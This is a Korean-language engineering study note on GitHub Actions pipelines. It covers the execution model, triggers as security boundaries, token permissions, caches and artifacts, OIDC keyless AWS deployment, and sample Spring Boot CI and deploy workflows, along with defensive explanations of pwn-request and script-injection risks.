# [2026-12-13] GitHub Actions CI/CD 파이프라인 — 실행 모델·캐시·아티팩트·OIDC 무키 배포, 그리고 pwn request 방어

> **한 줄 핵심 요약**: GitHub Actions를 이해하는 기준은 **"잡(job)은 매번 새 러너에서 시작하고, 잡 사이에는 파일시스템이 없다"** 하나입니다. 그래서 상태를 넘기는 합법적인 통로는 둘뿐이고 목적이 다릅니다 — **캐시**(키로 찾는, 덮어쓸 수 없는, 브랜치 스코프가 있는 성능 수단)와 **아티팩트**(이름으로 찾는, 잡 사이에 결과물을 넘기는 전달 수단). 여기에 **`GITHUB_TOKEN`의 최소 권한(`permissions`)** 과 **시크릿을 장기 키 대신 OIDC 단기 토큰으로 바꾸는 것**이 2026년 기준 실무 기본값입니다. 사고는 대부분 네 곳에서 납니다 — ① `pull_request_target`에서 포크 PR 코드를 체크아웃해 시크릿을 실행시키는 **pwn request**, ② `run:` 안에 `${{ github.event.* }}`를 직접 보간하는 **스크립트 인젝션**, ③ `permissions` 미지정으로 GHCR push·PR 코멘트가 **403**으로 막히는 것, ④ 캐시 키를 `latest`처럼 고정해 **오래된 의존성으로 빌드**되는 것. (Docker 격리는 11-20, K8s 무중단 배포는 11-26, 관측성은 11-30, Nginx는 12-04, VPC는 12-08 노트와 이어집니다. 기준: 2026-12 시점 `actions/checkout@v7`, `actions/setup-java@v6`, `actions/cache@v6`, `actions/upload-artifact@v7`, `gradle/actions@v6`, 러너 라벨 `ubuntu-latest`=Ubuntu 26.04 — **액션 메이저 버전은 1년에 한두 번씩 올라가므로** 적용 전 각 릴리스 노트를 확인해야 합니다.)

---

## 1. 개념 및 동작 원리

### 1.1 실행 모델 — 이벤트 → 워크플로우 → 잡 → 스텝

```text
이벤트 (push / pull_request / schedule ...)
   │  on: 의 브랜치·경로 필터와 매칭
   ▼
워크플로우 (.github/workflows/ci.yml) — 잡 그래프를 선언
   │  needs 로 순서·의존 결정, 나머지는 병렬
   ├── job build   → 러너 A (새 VM. 체크아웃부터 다시)
   ├── job test    → 러너 B (A 의 /workspace 와 무관)
   └── job deploy  → 러너 C (environment 승인 대기 가능)
                      └ 스텝 1, 2, 3 ... (같은 러너, 같은 워크스페이스)
```

| 단위 | 실행 위치 | 격리 수준 | 상태 공유 |
| --- | --- | --- | --- |
| **워크플로우** | 잡들의 집합 | 잡끼리 병렬·독립 | 없음(아티팩트·캐시·`needs` 출력으로만) |
| **잡** | GitHub-hosted 러너 1대 | **가상 머신 단위로 새로 생성**, 종료 시 폐기 | 잡 안에서는 파일시스템 공유 |
| **스텝** | 같은 러너의 같은 워크스페이스 | 프로세스 경계만 | 파일, `$GITHUB_ENV`, `$GITHUB_OUTPUT` |
| **액션** | 스텝 안에서 실행되는 코드 | Node/JS 액션 또는 컨테이너 | 입력(`with`)·출력(`outputs`) |

- **"내 로컬에서는 되는데 CI에서만 깨진다"의 절반은 이 격리 모델에서 나옵니다.** 이전 잡이 만든 파일은 없고, 셸 환경변수도 다음 잡으로 넘어가지 않습니다. `cd`·`export`는 **스텝 하나 안에서만** 유효합니다.
- **스텝 간 값 전달은 세 가지뿐**입니다. ① 파일시스템 ② `echo "KEY=value" >> $GITHUB_ENV`(다음 스텝부터 환경변수) ③ `echo "name=value" >> $GITHUB_OUTPUT` + `steps.<id>.outputs.name`. **`::set-output` 명령은 폐기**되었습니다.
- **잡은 기본 병렬**이고, 하나가 실패하면 나머지는 취소됩니다. 매트릭스는 `fail-fast: true`가 기본이라 **한 조합이 실패하면 나머지 조합이 즉시 취소**됩니다(전부 보고 싶으면 `fail-fast: false`).
- **워크스페이스는 "저장소를 체크아웃한 디렉터리"** 입니다. `actions/checkout`을 호출하지 않으면 작업 디렉터리는 비어 있고, **기본 `fetch-depth: 1`(얕은 클론)** 이라 `git describe`·태그 기반 버저닝이 깨집니다.
- **잡 타임아웃 기본값은 360분**입니다. `timeout-minutes`를 잡·스텝에 두지 않으면, 멈춘 테스트가 6시간 동안 러너를 잡습니다.

### 1.2 워크플로우 파일의 다섯 축

| 축 | 위치 | 실무에서 정하는 것 |
| --- | --- | --- |
| **트리거** | `on:` | 어떤 이벤트·브랜치·경로에서 도는가(보안 경계까지 결정) |
| **권한** | `permissions:` | `GITHUB_TOKEN`이 무엇을 쓸 수 있는가 |
| **동시성** | `concurrency:` | 같은 그룹의 실행을 취소할지, 줄 세울지 |
| **환경** | `env:` | 커밋 SHA·JAVA_HOME 같은 공통 값(시크릿은 여기 두지 않음) |
| **잡** | `jobs.<id>:` | `runs-on`·`needs`·`if`·`strategy`·`services`·`environment`·`steps` |

```yaml
# .github/workflows/ci.yml — 골격만 남긴 최소 형태
name: ci

on:
  push:
    branches: [main]
    paths-ignore: ['**/*.md', 'docs/**']   # 문서만 바뀌면 빌드 생략
  pull_request:
    branches: [main]
  workflow_dispatch:                       # 수동 실행 버튼

permissions:
  contents: read                           # 기본을 read 로 깔고, 필요한 잡에서만 올린다

concurrency:
  group: ci-${{ github.workflow }}-${{ github.ref }}
  cancel-in-progress: ${{ github.event_name == 'pull_request' }}

jobs:
  build:
    runs-on: ubuntu-24.04                  # ubuntu-latest 는 시점에 따라 바뀐다 → 필요하면 고정
    timeout-minutes: 20
    steps:
      - run: echo "여기에 빌드"
```

- **`concurrency`는 "실행 중 1개 + 대기 1개"** 만 유지합니다. 같은 그룹에 새 실행이 오면 **대기 중이던 것은 취소**되고 새 실행이 대기합니다. 그래서 PR은 `cancel-in-progress: true`(이전 커밋 검증은 의미 없음), **배포는 `false`**(취소된 배포가 남기는 반쯤 적용된 상태가 더 위험)로 나눕니다.
- **그룹 이름에 `github.ref`를 넣지 않은 배포 그룹**을 따로 두는 것이 정석입니다. 브랜치별로 그룹이 갈리면 서로 다른 브랜치의 배포가 동시에 돌 수 있습니다.

### 1.3 트리거 선택이 곧 보안 경계

| 트리거 | 도는 시점 | 시크릿 | 토큰 권한 | 주의 |
| --- | --- | --- | --- | --- |
| `push` | 브랜치에 푸시 | 있음 | 기본(설정) 권한 | `branches`·`paths` 필터로 범위를 좁힘 |
| `pull_request` | PR 열림·갱신(merge 결과 기준) | **포크 PR은 없음** | **읽기 전용** | 외부 기여 코드 검증은 여기서 |
| `pull_request_target` | PR 이벤트, **base 브랜치 컨텍스트** | **있음** | **쓰기 가능** | **포크 코드 체크아웃 금지** — pwn request |
| `workflow_dispatch` | 수동·API | 있음 | 기본 권한 | 입력값은 그대로 신뢰하지 않음 |
| `schedule` | cron(**UTC**) | 있음 | 기본 권한 | 기본 브랜치만, **60일 무활동 시 자동 비활성화** |
| `workflow_run` | 다른 워크플로우 종료 후 | 있음 | 쓰기 가능 | 앞 워크플로우 산출물을 **데이터로만** 취급 |
| `workflow_call` | 다른 워크플로우가 호출 | 호출자 것을 상속 | 호출자 것을 상속 | 재사용 워크플로우(중첩 4단계까지) |
| `release` / `merge_group` | 릴리스 발행 / 머지 큐 | 있음 | 기본 권한 | 태그·머지 큐 기반 배포 |

- **`pull_request`는 "포크 코드를 안전하게 검증하는 자리"** 입니다. 포크에서 온 PR은 ① 저장소 시크릿이 주입되지 않고 ② `GITHUB_TOKEN`이 읽기 전용이며 ③ **최초 기여자의 PR은 유지보수자 승인 전까지 실행되지 않습니다**(기본 설정: Require approval for first-time contributors). 시크릿이 필요한 통합 테스트는 이 트리거에서 돌 수 없습니다.
- **`pull_request_target`은 "base 저장소 권한으로 도는" 트리거**입니다. 라벨 부착·코멘트·커버리지 업로드처럼 **PR 내용을 실행하지 않고 권한이 필요한 작업**에만 씁니다. 여기서 `ref: ${{ github.event.pull_request.head.sha }}`나 `repository: ${{ github.event.pull_request.head.repo.full_name }}`로 포크 코드를 체크아웃한 뒤 빌드·테스트를 돌리면, **공격자가 PR 본문에 넣은 코드가 시크릿과 쓰기 토큰을 손에 쥡니다.**
- **2026-06-18 변경**: `actions/checkout` v7이 이 패턴을 **기본 거부**합니다. `pull_request_target`(과 `workflow_run` 중 `event`가 `pull_request*`인 경우)에서 **포크 PR의 head/merge 커밋을 체크아웃하려 하면 실패**합니다. 2026-07-20에 지원되는 다른 메이저 버전으로도 백포트되어, **`@v4`처럼 플로팅 태그를 쓴 워크플로우는 자동 적용**됩니다. 불가피한 워크플로우는 옵트아웃 입력(`allow-unsafe-pr-checkout`)을 써야 하고, 그 순간 리뷰 대상이 됩니다.
- **이 변경이 막지 못하는 것**: `run:` 블록에서 `git fetch`·`gh pr checkout`으로 직접 가져와 실행하는 경우, `issue_comment` 등 다른 이벤트로 유발되는 pwn request. **"체크아웃 액션이 막아 주니 안전"이 아니라 "체크아웃 경로를 하나로 통일"** 이 목적입니다.
- **`schedule`의 cron은 UTC**입니다. 한국 시간 오전 9시는 `0 0 * * *`입니다. GitHub는 부하가 몰리면 예약 실행을 **수 분~수십 분 지연**시키고, 저장소에 60일간 커밋 활동이 없으면 스케줄 워크플로우를 **자동으로 비활성화**합니다(알림 메일이 오고, 다시 켜야 합니다).
- **`workflow_run`은 "권한 있는 후속 작업"** 패턴입니다. 포크 PR 워크플로우(`pull_request`)에서 아티팩트만 만들고, `workflow_run`으로 깨어난 두 번째 워크플로우가 그 아티팩트를 받아 배포·코멘트를 합니다. **단, 아티팩트를 실행 파일로 쓰면 안 됩니다**(포크가 만든 바이너리를 신뢰하는 순간 같은 구멍이 열립니다).

### 1.4 `GITHUB_TOKEN`과 `permissions`

| 항목 | 동작 |
| --- | --- |
| 발급 | 워크플로우 실행 시 자동 발급, **잡 단위로 새 토큰** |
| 수명 | **해당 잡이 끝나면 폐기** (최대 24시간) |
| 기본값 | **새 개인 저장소는 `contents`·`packages` 읽기 전용** (2023-02 변경). 기존 저장소·조직은 설정에 따름 |
| 명시 시 | `permissions:`를 쓰면 **나열하지 않은 스코프는 전부 `none`** |
| 한계 | 이 토큰으로 만든 이벤트는 **새 워크플로우를 트리거하지 않음**(재귀 방지). `workflow_dispatch`·`repository_dispatch`는 예외 |
| 한계 | 보호 규칙이 걸린 브랜치로의 직접 push는 거부될 수 있음, PR 생성·승인은 저장소 설정에 따름 |

```yaml
# 잡 단위로 필요한 만큼만 올린다 (워크플로우 전체 기본은 read)
permissions:
  contents: read

jobs:
  comment:
    runs-on: ubuntu-24.04
    permissions:
      contents: read
      pull-requests: write     # 이 잡만 PR 코멘트 가능
    steps:
      - name: Comment build result
        run: |
          gh pr comment "$PR" --body "빌드 결과: 통과" -R "$REPO"
        env:
          GH_TOKEN: ${{ secrets.GITHUB_TOKEN }}
          PR: ${{ github.event.pull_request.number }}
          REPO: ${{ github.repository }}
```

- **`contents: write`가 없으면 `git push`가 403**입니다. 반대로 필요한 곳에만 올리면, 액션이 탈취되거나 스크립트 인젝션이 성공해도 **피해 범위가 그 잡의 스코프로 제한**됩니다.
- **`id-token: write`는 OIDC 전용**입니다. 이 권한이 없으면 클라우드가 단기 자격 증명을 발급하지 않습니다.
- **`packages: write`가 없으면 GHCR push가 403**(`Resource not accessible by integration`)입니다. 실무에서 가장 자주 만나는 403입니다.

### 1.5 캐시 — "키가 곧 무효화 정책"

`actions/cache`의 복원 순서는 **① 키 정확 일치 → ② 키 부분 일치 → ③ `restore-keys`를 순서대로 부분 일치**입니다. 정확 일치가 없으면(=cache miss) 잡이 **성공했을 때** 그 키로 새 캐시를 저장합니다.

| 규칙 | 값·동작 | 실무 의미 |
| --- | --- | --- |
| **불변(immutable)** | 같은 키로 **덮어쓸 수 없음**. 새 내용은 새 키 | `key: gradle-latest` 같은 고정 키는 **영원히 최초 캐시만** 씀 |
| 키 길이 | 최대 **512자** | 실패 원인이 됨 |
| 브랜치 스코프 | 기본 브랜치 캐시는 모든 브랜치에서 복원 가능. **기능 브랜치·PR 캐시는 그 브랜치에서만** | PR 첫 실행은 항상 miss → 기본 브랜치에서 캐시를 **워밍**해 두어야 PR이 이득 |
| 저장 한도 | 저장소당 기본 **10GB**, 마지막 접근 후 **7일** 미사용 시 삭제 | 초과 시 LRU로 밀려남(캐시 스래싱) |
| 속도 제한 | 업로드 200회/분, 다운로드 1500회/분 | 매트릭스 대량 실행에서 걸릴 수 있음 |
| 보안 | **포크는 base 브랜치 캐시를 읽을 수 있음** | 캐시 경로에 토큰·`.env`·키스토어를 넣지 않음 |

```yaml
# Java/Gradle 의존성 캐시 — 키에 OS·의존성 파일 해시를 넣는다
- name: Cache Gradle
  uses: actions/cache@v6
  with:
    path: |
      ~/.gradle/caches
      ~/.gradle/wrapper
    key: ${{ runner.os }}-gradle-${{ hashFiles('**/*.gradle*', '**/gradle-wrapper.properties', '**/gradle/libs.versions.toml') }}
    restore-keys: |
      ${{ runner.os }}-gradle-
```

- **`restore-keys`가 있어야 부분 일치로 이전 캐시를 받아 "증분"이 됩니다.** 없으면 의존성을 하나 추가할 때마다 완전 콜드 스타트입니다.
- **`cache-hit` 출력은 "정확 일치"일 때만 `true`** 입니다. 부분 일치로 복원된 경우도 `false`이므로, 이 값을 가지고 "의존성 설치를 건너뛰는" 판단을 하면 안 됩니다.
- **`setup-java`의 `cache: gradle`과 `gradle/actions/setup-gradle`은 다른 물건**입니다.

| 수단 | 캐시하는 것 | 빌드 캐시 | 포크 PR 기본값 |
| --- | --- | --- | --- |
| `actions/setup-java` + `cache: gradle` | `~/.gradle/caches`, `~/.gradle/wrapper` (의존성) | 없음 | 읽기 전용 |
| `gradle/actions/setup-gradle@v6` | 의존성 + **Gradle 빌드 캐시**·configuration cache 등록 | 있음 | `cache-read-only` 기본 적용 |

- **둘을 동시에 쓰면 같은 경로를 두 번 저장**하려다 충돌·낭비가 생깁니다. Gradle 프로젝트라면 **`setup-gradle` 하나로 통일**하는 편이 낫습니다.
- **`cache-read-only`**: 기본 브랜치가 아니거나 포크 PR이면 쓰기 없이 읽기만 합니다. PR이 캐시를 오염시키지 못하게 하는 장치이고, `${{ github.ref != 'refs/heads/main' }}`처럼 명시할 수 있습니다.

### 1.6 아티팩트 — 잡 사이의 유일한 합법적 전달 통로

`actions/upload-artifact` v4에서 백엔드가 바뀌어 **동작이 달라진 부분**이 있습니다.

| 항목 | v4 이후 동작 |
| --- | --- |
| 불변성 | 업로드된 아티팩트는 **수정 불가**. 덮어쓰려면 `overwrite: true`(새 ID로 재생성) |
| 이름 | **이름이 곧 식별자**. 같은 이름으로 여러 번 업로드하면 **실패** → 매트릭스에서는 `name: report-${{ matrix.os }}` |
| 숨김 파일 | **기본 제외**(v4.4+). 필요하면 `include-hidden-files: true` |
| 묶음 형식 | 항상 **Zip**. 개별 파일만 골라 받을 수는 없음 |
| 잡당 개수 | **500개** 한도 |
| 보존 | 저장소 설정의 보존 기간(기본 90일) 후 삭제, `retention-days`로 단축 |
| v7 추가 | `archive: false`로 **단일 파일 무압축 직접 업로드**(glob이 여러 파일이면 실패, `name`은 무시되고 파일명이 됨) |

```yaml
jobs:
  build:
    runs-on: ubuntu-24.04
    steps:
      - uses: actions/checkout@v7
      - run: ./gradlew build
      - uses: actions/upload-artifact@v7
        with:
          name: jar
          path: build/libs/*.jar
          retention-days: 7

  deploy:
    needs: build                       # ★ 아티팩트를 받으려면 의존 선언이 먼저
    runs-on: ubuntu-24.04
    steps:
      - uses: actions/download-artifact@v7
        with:
          name: jar
          path: dist
      - run: ls -al dist
```

**캐시와 아티팩트를 헷갈리면 설계가 무너집니다.**

| | 캐시 | 아티팩트 |
| --- | --- | --- |
| 목적 | **속도**(재사용 가능한 의존성) | **전달·보관**(빌드 산출물, 테스트 리포트) |
| 찾는 방법 | 키 + 부분 일치 | **이름** |
| 덮어쓰기 | 불가(새 키 필요) | `overwrite`로만 |
| 없을 때 | 조용히 miss → 다시 받으면 됨 | **없으면 실패**(`needs` 누락이면 즉시 에러) |
| 보존 | 7일 미사용 시 삭제(휘발) | 설정된 보존 기간 동안 유지 |
| 범위 | 브랜치 스코프 | **워크플로우 실행(run) 범위** |

- **"빌드 결과 jar를 캐시에 넣는" 설계는 틀렸습니다.** 캐시는 휘발·부분 일치이고 브랜치 스코프라, 다른 브랜치의 배포 잡이 **엉뚱한 jar**를 집을 수 있습니다.
- **매트릭스에서 이름을 겹치면** `Artifact with the name ... already exists`로 실패합니다. `merge-multiple: true` + `pattern:`으로 내려받는 조합을 씁니다.

### 1.7 시크릿과 OIDC — 장기 키를 없애는 방향

시크릿은 **조직 / 저장소 / 환경(environment)** 세 층에 저장되고, 이름이 같으면 **가장 좁은 범위(환경)가 이깁니다.** `environment: production`을 잡에 붙이면 그 환경의 시크릿만 보이고, **필수 리뷰어·대기 시간·브랜치 제한**도 함께 적용됩니다.

- **포크 PR에는 시크릿이 전달되지 않습니다**(빈 문자열). "CI에서만 API 키가 비어 있다"면 트리거가 `pull_request`인지 먼저 확인합니다.
- **로그 마스킹은 문자열 치환**입니다. 출력이 마스킹되면 `***`로 바뀌지만, **base64·URL 인코딩·한 글자씩 쪼개 출력·JSON 이스케이프**로 형태가 바뀌면 그대로 노출됩니다. `set -x`, `curl -v`, 디버그 로그를 CI에서 켜지 않는 이유입니다.
- **`secrets: inherit`은 재사용 워크플로우에 시크릿을 통째로 넘깁니다.** 편하지만 경계가 사라지므로, 호출되는 워크플로우가 신뢰 경계 안에 있을 때만 씁니다.

**OIDC는 "장기 자격 증명을 저장하지 않는" 방식입니다.** 잡에 `id-token: write`를 주면 GitHub가 **그 워크플로우·브랜치·환경을 주장(claim)하는 서명된 JWT**를 발급하고, 클라우드가 그 claim을 검증해 **짧은 수명의 자격 증명**을 줍니다. 저장소에 `AWS_SECRET_ACCESS_KEY`를 두지 않으므로 유출·회전 문제가 사라집니다.

```yaml
jobs:
  deploy:
    runs-on: ubuntu-24.04
    environment: production            # 승인·브랜치 제한을 여기서 건다
    permissions:
      contents: read
      id-token: write                  # ★ OIDC 토큰 발급 권한
    steps:
      - uses: actions/checkout@v7
      - uses: aws-actions/configure-aws-credentials@v6
        with:
          role-to-assume: arn:aws:iam::123456789012:role/gha-deploy-prod
          role-session-name: gha-${{ github.run_id }}
          aws-region: ap-northeast-2
      - run: aws sts get-caller-identity
```

**IAM 역할의 신뢰 정책** — `sub` 조건으로 "이 저장소의 이 브랜치"만 허용합니다.

```json
{
  "Condition": {
    "StringEquals": {
      "token.actions.githubusercontent.com:aud": "sts.amazonaws.com"
    },
    "StringLike": {
      "token.actions.githubusercontent.com:sub": "repo:Ori-Gui/my-app:ref:refs/heads/main"
    }
  }
}
```

- **`sub`를 `repo:owner/repo:*`로 두면 모든 브랜치·PR이 그 역할을 쓸 수 있습니다.** `ref:refs/heads/main`이나 `environment:production`까지 좁히는 것이 최소 권한입니다.
- **`aud` 검증을 빠뜨리면** 다른 서비스용 토큰이 재사용될 수 있습니다. AWS는 `sts.amazonaws.com`을 요구합니다.

### 1.8 러너 이미지와 비용

| 라벨 | 내용 |
| --- | --- |
| `ubuntu-latest` | 현재 **Ubuntu 26.04**(2026-12 기준). 시점에 따라 이동하므로 재현성이 중요하면 `ubuntu-24.04`처럼 고정 |
| `ubuntu-24.04`, `ubuntu-22.04` | 고정 버전 |
| `ubuntu-slim` | 경량 이미지(도구 최소) — 빌드 도구를 직접 설치해야 함 |
| `ubuntu-24.04-arm` 등 | ARM64 러너 |
| `windows-latest`, `macos-latest` | Windows Server 2025 / macOS 26 계열 |

- **공개 저장소의 표준 러너는 무료**입니다. 비공개 저장소는 플랜의 **포함 컴퓨트 사용량**을 소모하고(GitHub Free 기준 월 $12 상당), **아티팩트 저장 500MB·캐시 10GB**가 별도 한도입니다. self-hosted 러너는 컴퓨트 비용이 들지 않습니다.
- **`ubuntu-latest`가 올라가면 조용히 깨지는 것들**: 기본 JDK·Node·Python 버전, 컨테이너 런타임 설정, 미리 설치된 DB 클라이언트. 운영 파이프라인은 **이미지를 고정**하는 편이 안전합니다.
- **표준 러너의 디스크는 넉넉하지 않습니다.** 대용량 도커 이미지 여러 개를 빌드하면 `no space left on device`가 납니다. `docker image prune`, 불필요한 아티팩트 제거, 필요하면 larger runner를 검토합니다.

### 1.9 Jenkins와 무엇이 다른가

| 항목 | GitHub Actions | Jenkins |
| --- | --- | --- |
| 정의 위치 | 저장소 안 `.github/workflows/*.yml` | Jenkinsfile(권장) 또는 UI Job |
| 실행 환경 | GitHub-hosted(관리 불필요) / self-hosted | 자체 컨트롤러 + 에이전트 운영 |
| 인증·권한 | `GITHUB_TOKEN` + OIDC로 클라우드 단기 자격 증명 | Credentials 플러그인(장기 키 저장이 흔함) |
| 확장 | Marketplace 액션(포크·SHA 고정 필요) | 플러그인(버전 지옥·업그레이드 부담) |
| 트리거 | 이벤트 기반이 1급 시민(PR·릴리스·스케줄) | SCM polling·webhook·cron |
| 캐시·아티팩트 | 캐시(휘발·키 기반) / 아티팩트(run 범위) | workspace 재사용·`stash/unstash`·아티팩트 서버 |
| 디버깅 | 로그·재실행·`ACTIONS_STEP_DEBUG` | 콘솔 출력·replay·에이전트 접속 |
| 잘 맞는 곳 | GitHub에 코드가 있고 PR 중심 | 사내망·복잡한 승인 체계·이기종 레거시 빌드 |

- **실무에서는 둘을 같이 쓰기도 합니다.** GitHub Actions로 PR 검증·이미지 빌드, Jenkins(또는 ArgoCD)로 사내망 배포처럼 **권한 경계가 다른 단계를 분리**합니다.
- **자주 나오는 질문이 "무중단 배포를 Actions로 하면 되나"** 인데, 배포 오케스트레이션 자체는 K8s·ArgoCD·CodeDeploy가 담당하고 **Actions는 "트리거와 자격 증명"** 을 맡는 구조가 일반적입니다(11-26 K8s 롤아웃 노트와 이어짐).

---

## 2. 실무 적용 및 주의사항 (Edge Cases)

### 2.1 Spring Boot CI 기본형 — 통째로 쓰는 골격

```yaml
# .github/workflows/ci.yml
name: ci

on:
  push:
    branches: [main]
  pull_request:
    branches: [main]
  workflow_dispatch:

permissions:
  contents: read

concurrency:
  group: ci-${{ github.workflow }}-${{ github.ref }}
  cancel-in-progress: ${{ github.event_name == 'pull_request' }}

env:
  GRADLE_OPTS: "-Dorg.gradle.daemon=false -Dorg.gradle.jvmargs=-Xmx2g"

jobs:
  build:
    runs-on: ubuntu-24.04
    timeout-minutes: 20
    steps:
      - uses: actions/checkout@v7          # 기본 fetch-depth: 1

      - name: Validate Gradle wrapper
        uses: gradle/actions/wrapper-validation@v6

      - uses: actions/setup-java@v6
        with:
          distribution: temurin
          java-version: '21'
          # v6.3 부터 컴파일러 애노테이션(problem matcher)은 기본 꺼짐
          # PR diff 에 경고를 띄우려면 problem-matcher: true

      - uses: gradle/actions/setup-gradle@v6
        with:
          cache-read-only: ${{ github.ref != 'refs/heads/main' }}

      - name: Build & test
        run: ./gradlew build --no-daemon --stacktrace

      - name: Upload test report
        if: always()                        # 실패해도 리포트는 남긴다
        uses: actions/upload-artifact@v7
        with:
          name: test-report
          path: build/reports/tests/test
          retention-days: 7
          # build/reports 는 숨김 파일이 아니므로 그대로 올라간다
```

- **`./gradlew build`에 `clean`을 붙이지 마세요.** 빌드 캐시·증분 컴파일이 매번 무효가 됩니다. 깨끗한 상태가 필요하면 **워크플로우를 새로 돌리는 것**이 곧 클린 빌드입니다(러너가 새 VM).
- **`--no-daemon`은 CI 표준**입니다. 한 번 쓰고 버릴 러너에서 데몬은 메모리만 잡고, 프로세스가 남아 잡 종료를 지연시키기도 합니다.
- **`--stacktrace`(+`--info`)**: CI 로그는 나중에 볼 수 없으니 실패 시 필요한 정보를 남깁니다. 단, `--debug`는 시크릿 유출 위험이 있어 상시 사용하지 않습니다.
- **`gradle/actions/wrapper-validation`은 `gradle-wrapper.jar` 변조를 검사**합니다. 공급망 공격의 실제 사례가 있는 파일입니다.
- **`if: always()`를 빼면 테스트가 깨질 때 리포트가 사라져** 디버깅이 로그만 남습니다.
- **PR에서 통합 테스트가 필요하면** `pull_request` 트리거 + 서비스 컨테이너(2.2)로 해결합니다. 시크릿이 반드시 필요한 테스트는 `workflow_run` 후속 워크플로우로 분리합니다.

### 2.2 DB·Redis가 필요한 테스트 — 서비스 컨테이너 vs Testcontainers

```yaml
  integration-test:
    runs-on: ubuntu-24.04
    needs: build
    timeout-minutes: 20
    services:
      mysql:
        image: mysql:8.0
        env:
          MYSQL_ROOT_PASSWORD: root
          MYSQL_DATABASE: testdb
        ports: ['3306:3306']
        options: >-
          --health-cmd="mysqladmin ping -h 127.0.0.1 -proot"
          --health-interval=5s
          --health-timeout=3s
          --health-retries=20
      redis:
        image: redis:7.4
        ports: ['6379:6379']
        options: >-
          --health-cmd="redis-cli ping"
          --health-interval=5s
          --health-retries=20
    steps:
      - uses: actions/checkout@v7
      - uses: actions/setup-java@v6
        with:
          distribution: temurin
          java-version: '21'
      - uses: gradle/actions/setup-gradle@v6
      - name: Test with containers
        env:
          SPRING_DATASOURCE_URL: jdbc:mysql://127.0.0.1:3306/testdb?useSSL=false&allowPublicKeyRetrieval=true
          SPRING_DATASOURCE_USERNAME: root
          SPRING_DATASOURCE_PASSWORD: root
          SPRING_DATA_REDIS_HOST: 127.0.0.1
          SPRING_DATA_REDIS_PORT: '6379'
        run: ./gradlew test --no-daemon
```

| | 서비스 컨테이너 | Testcontainers |
| --- | --- | --- |
| 정의 위치 | 워크플로우 YAML | **테스트 코드**(로컬과 동일) |
| 대기 처리 | `--health-*` 옵션에 의존 | 자체 대기 전략(포트·로그·HTTP) |
| 로컬 재현성 | 낮음(CI 전용 설정) | **높음** |
| 기동 비용 | 잡 시작 시 1회 | 테스트 클래스마다(재사용 설정 가능) |
| 적합 | 여러 잡이 공유하는 고정 DB | 단위·슬라이스 테스트 다수 |

- **`--health-cmd`를 빼면 MySQL이 "포트는 열렸지만 초기화 중"일 때 연결이 거부**됩니다. `services`는 컨테이너 시작만 기다리지, DB 준비를 기다려 주지 않습니다.
- **`ports: ['3306:3306']`은 호스트(러너)에서 `127.0.0.1:3306`으로 접근**한다는 뜻입니다. 잡이 `container:`로 도는 경우에는 **서비스 이름이 호스트명**이 됩니다(`mysql:3306`).
- **Testcontainers는 러너에 Docker가 있어야** 동작합니다. `ubuntu-*` 러너에는 기본 설치되어 있지만, `container:` 잡 안에서는 소켓 마운트가 필요해 별도 설정이 듭니다.
- **`options`에 비밀번호를 넣는 것은 테스트용 자격 증명**이어야 합니다. 실제 운영 시크릿을 서비스 컨테이너에 넣지 않습니다.

### 2.3 이미지 빌드와 GHCR 푸시 — 403이 나는 지점

```yaml
  image:
    runs-on: ubuntu-24.04
    needs: build
    if: github.event_name == 'push' && github.ref == 'refs/heads/main'
    permissions:
      contents: read
      packages: write              # ★ 없으면 ghcr.io push 가 403
    steps:
      - uses: actions/checkout@v7

      - uses: docker/setup-buildx-action@v4

      - name: Login to GHCR
        run: echo "${{ secrets.GITHUB_TOKEN }}" | docker login ghcr.io -u "${{ github.actor }}" --password-stdin

      - uses: docker/build-push-action@v7
        with:
          context: .
          push: true
          tags: |
            ghcr.io/${{ github.repository }}:${{ github.sha }}
            ghcr.io/${{ github.repository }}:latest
          cache-from: type=gha
          cache-to: type=gha,mode=max
          provenance: true                    # 출처 증명(SLSA) 첨부
          sbom: true                          # SBOM 첨부
```

- **`docker login`의 사용자명은 `github.actor`, 비밀번호는 `GITHUB_TOKEN`** 입니다. PAT를 시크릿에 넣을 필요가 없습니다(포크 PR에서는 이 잡이 돌지 않게 `if`로 막습니다).
- **`type=gha` 캐시는 Actions 캐시 저장소를 씁니다.** 저장 한도(10GB)를 이미지 레이어가 잡아먹으면 Gradle 캐시가 밀려나므로, 큰 프로젝트는 **`mode=min`** 이나 별도 레지스트리 캐시(`type=registry`)를 검토합니다.
- **`latest` 태그만 쓰면 롤백이 불가능**합니다. `github.sha` 태그를 함께 남기고, 배포는 **SHA 태그**로 합니다.
- **멀티스테이지 빌드(11-20 노트)와 함께** 쓰면 최종 이미지에 JDK·Gradle 캐시가 남지 않습니다. CI는 `linux/amd64`만 빌드하고, ARM이 필요하면 `platforms`와 QEMU 비용을 따져야 합니다.

### 2.4 배포 잡 — environment·동시성·스모크 테스트

```yaml
  deploy:
    runs-on: ubuntu-24.04
    needs: [build, image]
    if: github.event_name == 'push' && github.ref == 'refs/heads/main'
    environment:
      name: production                 # 필수 리뷰어·브랜치 제한을 여기서 건다
      url: https://app.example.com
    permissions:
      contents: read
      id-token: write                  # OIDC
    concurrency:
      group: deploy-production         # 브랜치와 무관하게 직렬화
      cancel-in-progress: false        # 배포는 취소하지 않는다
    timeout-minutes: 30
    steps:
      - uses: aws-actions/configure-aws-credentials@v6
        with:
          role-to-assume: arn:aws:iam::123456789012:role/gha-deploy-prod
          aws-region: ap-northeast-2

      - name: Roll out new task definition
        run: |
          aws ecs update-service \
            --cluster prod-cluster \
            --service api \
            --force-new-deployment
          aws ecs wait services-stable \
            --cluster prod-cluster \
            --services api

      - name: Smoke test
        run: |
          for i in $(seq 1 10); do
            code=$(curl -s -o /dev/null -w '%{http_code}' https://app.example.com/actuator/health/readiness)
            [ "$code" = "200" ] && exit 0
            sleep 5
          done
          echo "readiness check failed"; exit 1
```

- **`environment`에 필수 리뷰어를 걸면** 그 잡은 사람이 승인할 때까지 **대기 상태**로 멈춥니다(무료 플랜 개인 저장소에서도 사용 가능). 배포 권한을 파이프라인이 아니라 **사람에게** 두는 장치입니다.
- **`aws ecs wait services-stable` 없이 끝내면** 워크플로우는 성공인데 서비스는 계속 재시작 중일 수 있습니다. **배포 성공 = 트래픽을 받는 상태**입니다.
- **스모크 테스트는 readiness 엔드포인트**를 봅니다(11-26 노트의 Probe 설계와 같은 기준). `liveness`는 프로세스 생존만 보므로 배포 검증에 부족합니다.
- **`cancel-in-progress: false`** 는 "새 실행이 와도 진행 중인 배포를 죽이지 않는다"는 뜻입니다. 대신 **대기 중인 이전 실행은 취소**되므로, 배포가 몰리면 마지막 것만 남습니다. 순서 보장이 필요하면 `needs`·environment 규칙으로 설계합니다.

